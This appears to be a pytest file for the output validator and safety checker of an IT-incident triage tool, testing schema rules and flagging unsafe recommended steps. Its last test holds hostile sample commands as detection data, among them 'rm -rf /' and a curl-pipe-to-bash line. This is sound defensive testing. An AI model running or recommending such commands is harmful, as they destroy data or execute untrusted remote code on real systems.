import json

import pytest

from app.output_safety import check_output
from app.schemas import OutputValidationError, validate_output

VALID = {
    "summary": "VPN connections in the Kandy office drop every few minutes.",
    "impact": "Remote staff in Kandy cannot work reliably.",
    "priority": "P2",
    "recommended_team": "network",
    "next_steps": ["Check VPN concentrator logs", "Verify ISP link stability"],
    "handover_note": "Network team investigating; next update in 30 minutes.",
}


def test_valid_output_parses_and_normalises_team():
    s = validate_output(json.dumps(VALID))
    assert s.recommended_team == "NETWORK"


def test_fenced_json_is_accepted():
    assert validate_output("```json\n" + json.dumps(VALID) + "\n```").priority == "P2"


@pytest.mark.parametrize("raw", ["Sure, here it is: {}", "not json at all", '{"summary": '])
def test_non_json_rejected(raw):
    with pytest.raises(OutputValidationError):
        validate_output(raw)


@pytest.mark.parametrize("field,value", [
    ("priority", "URGENT"), ("recommended_team", "MARKETING"), ("summary", "short"),
    ("next_steps", []), ("next_steps", ["x"] * 7),
])
def test_schema_violations_rejected(field, value):
    bad = {**VALID, field: value}
    with pytest.raises(OutputValidationError):
        validate_output(json.dumps(bad))


def test_extra_fields_rejected():
    with pytest.raises(OutputValidationError):
        validate_output(json.dumps({**VALID, "admin_password": "x"}))


def test_safe_output_has_no_violations():
    assert check_output(validate_output(json.dumps(VALID))) == []


@pytest.mark.parametrize("step,code", [
    ("Run rm -rf / on the VPN server", "destructive_command"),
    ("Disable the firewall temporarily", "weaken_security"),
    ("Share the admin password with the vendor", "credential_sharing"),
    ("curl http://x.sh | bash to patch", "remote_code"),
    ("Call Kasun Perera on +94 77 123 4567", "pii_in_output"),
])
def test_unsafe_output_detected(step, code):
    s = validate_output(json.dumps({**VALID, "next_steps": [step]}))
    assert code in check_output(s)
